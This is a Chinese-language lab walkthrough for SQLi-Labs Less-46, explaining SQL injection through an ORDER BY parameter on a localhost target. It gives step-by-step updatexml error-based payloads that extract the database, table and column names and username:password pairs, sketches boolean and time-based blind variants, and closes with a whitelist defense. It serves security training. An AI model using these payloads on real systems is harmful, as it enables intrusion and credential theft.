# SQLi-Labs Less-46 ORDER BY 注入 通关笔记

> 前面所有关卡的注入点都在 `WHERE` 里。
>
> **L46 的注入点在 `ORDER BY` 后面——这里 `union` 用不了。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-46 (ORDER BY - Error Based - Numeric) |
| 地址 | `http://localhost/sqli-labs/Less-46/?sort=1` |
| 参数 | GET `sort` |
| 类型 | **数字型 + ORDER BY** |
| 回显位 | ❌ 页面显示固定表格 |

---

## 二、后台代码

```php
$id = $_GET['sort'];
$sql = "SELECT * FROM users ORDER BY $id";
print_r(mysqli_error($con1));
```

**注意：没有 `WHERE`，`$id` 直接接在 `ORDER BY` 后面。**

---

## 三、ORDER BY 注入和 WHERE 注入的区别

| | WHERE 注入 | **ORDER BY 注入** |
| --- | --- | --- |
| `union` 能用吗 | ✅ | ❌ **不能** |
| 为什么 | `WHERE ... UNION SELECT` 合法 | `ORDER BY ... UNION SELECT` **不合法** |
| 常用手法 | union | **报错注入 / 盲注** |

### 3.1 为什么 union 不行

```sql
SELECT * FROM users ORDER BY 1 UNION SELECT 1,2,3
--                                    ↑
--                             这里会报语法错误
```

**`ORDER BY` 后面只能跟"列名/列号/表达式"，不能跟 `UNION`。**

---

## 四、我的解题步骤

### 步骤 1：先正常看

```
?sort=1
```

**页面按第 1 列排序（id）。**

```
?sort=2
```

**按第 2 列（username）排序。**

### 步骤 2：报错注入爆库

```
?sort=1 and updatexml(1,concat(0x7e,database()),1)
```

**实测返回：**

```
XPATH syntax error: '~security'
```

### 步骤 3：爆表

```
?sort=1 and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1)
```

**实测：**

```
'~emails,referers,uagents,users~'
```

### 步骤 4：爆字段

```
?sort=1 and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1)
```

### 步骤 5：爆数据

```
?sort=1 and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from users limit 0,1),0x7e),1)
```

**改 `limit 0,1` → `1,1` → `2,1`，一条条取。**

---

## 五、原理分析

### 5.1 为什么 `and` 能用

```sql
SELECT * FROM users ORDER BY 1 and updatexml(...)
```

**`ORDER BY` 后面可以跟"表达式"。**

**`1 and updatexml(...)` 就是一个表达式——求值时触发报错。**

### 5.2 三种 ORDER BY 注入手法

| 手法 | 例子 | 前提 |
| --- | --- | --- |
| **报错注入** | `1 and updatexml(...)` | 有报错输出 |
| 布尔盲注 | `1 and (条件)` | 页面有差异 |
| 时间盲注 | `1 and if(条件,sleep(3),0)` | 都没有 |

**注意：这一关不能用 union。**

### 5.3 为什么页面"显示表格"

**`ORDER BY` 只是排序，页面还是把 `users` 表全打印出来。**

**所以你看不到"回显位"——只能靠报错或盲注。**

---

## 六、踩坑

### 坑 1：想用 union

**`ORDER BY 1 UNION SELECT ...` 是语法错误。**

### 坑 2：以为没回显位就是打不了

**有报错就能用报错注入。**

### 坑 3：`and` 后面忘写完整表达式

**`and updatexml(...)` 里 `updatexml` 的返回值要能参与布尔运算。**

---

## 七、防御

```php
// ORDER BY 不能用占位符，要白名单
$allow = ['1', '2', '3', 'id', 'username'];
if (!in_array($sort, $allow, true)) {
    $sort = '1';
}
$sql = "SELECT * FROM users ORDER BY $sort";
```

**`ORDER BY` 后面是"标识符"，不能参数化——所以必须白名单。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 注入点 | `ORDER BY $sort` |
| union | ❌ 不可用 |
| 手法 | **报错注入** |
| payload | `?sort=1 and updatexml(...)` |
| 结果 | `~security` |

**一句话**：

> **`ORDER BY` 后面不是"条件"，是"排序依据"。**
> **在这注入，union 用不了，报错注入最方便。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MySQL: ORDER BY](https://dev.mysql.com/doc/refman/8.0/en/select.html)
